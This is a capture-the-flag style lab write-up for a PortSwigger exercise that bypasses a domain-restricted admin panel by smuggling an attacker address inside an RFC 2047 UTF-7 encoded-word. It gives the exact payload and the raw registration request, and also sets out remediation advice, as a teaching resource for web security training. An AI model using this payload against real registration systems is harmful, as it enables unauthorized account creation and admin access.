# Lab: Bypassing Access Controls Using Email Address Parsing Discrepancies

**Category:** Business Logic Vulnerabilities
**Difficulty:** Expert
**Lab link:** [Bypassing access controls using email address parsing discrepancies](https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-bypassing-access-controls-using-email-address-parsing-discrepancies)

## Overview

The application restricts admin panel access to `@ginandjuice.shop` email addresses. It validates incoming email addresses but uses a different library to actually deliver registration confirmation emails. By crafting an **RFC 2047 encoded-word** payload using **UTF-7 encoding**, we can smuggle the real destination address past the validator while the mail library decodes and delivers to our exploit server.

## Key Concepts

- **RFC 2047 encoded-words:** A MIME encoding standard that allows non-ASCII characters in email headers. Format: `=?charset?encoding?encoded-text?=`. The mail library decodes these before delivery; the validator may not.
- **UTF-7 encoding:** A 7-bit ASCII-safe encoding for Unicode. The `@` character encodes as `&AEA-` and space as `&ACA-`. Crucially, the application's validator does not recognize UTF-7 encoded-words, so it treats them as literal text.
- **Parsing discrepancy:** The validator checks the raw string (sees `@ginandjuice.shop` as the domain and passes it). The mail library decodes the encoded-word and routes the email to the attacker's server.

## Exploit Flow

### Step 1 — Identify the restriction

Attempting to register with `foo@exploit-server.net` fails. The app requires a `@ginandjuice.shop` email.

### Step 2 — Craft the UTF-7 encoded-word payload

In UTF-7:
- `@` → `&AEA-`
- space → `&ACA-`

Payload:
```
=?utf-7?q?attacker&AEA-YOUR-EXPLOIT-SERVER&ACA-?=@ginandjuice.shop
```

What each system sees:
- **Validator (raw string):** domain is `ginandjuice.shop` → access check passes ✓
- **Mail library (decoded):** address becomes `attacker@YOUR-EXPLOIT-SERVER` → delivers there

### Step 3 — Send the registration request via Burp Repeater

Bypass the browser's `type="email"` validation by sending the request directly in Repeater:

```
POST /register HTTP/2
...

csrf=TOKEN&username=hack&email==?utf-7?q?attacker&AEA-exploit-XXXX.exploit-server.net&ACA-?=@ginandjuice.shop&password=lol
```

### Step 4 — Confirm the account

Open the exploit server's email client. The confirmation email arrives there. Click the confirmation link.

### Step 5 — Access admin and delete carlos

Log in with the registered account → `/admin` → delete carlos → lab solved.

## Remediation

- Always decode and normalize email addresses **before** validating them — never validate the raw, encoded string.
- Use a single, well-vetted email parsing library throughout the entire registration pipeline (validation, access control, and delivery).
- Treat RFC 2047 encoded-words as potentially adversarial input and either reject them or fully decode before any security check.
- Restrict access control decisions to server-side session data rather than user-supplied email strings.

## Key Takeaways

- Different components of the same application can interpret the same string in completely different ways — this is the root cause of parsing discrepancy bugs.
- RFC 2047 and UTF-7 are rarely filtered because they look like benign MIME headers. Always test exotic encoding schemes against access control boundaries.
- Read PortSwigger Research: ["Splitting the Email Atom"](https://portswigger.net/research/splitting-the-email-atom) for the full taxonomy of email parsing attacks.
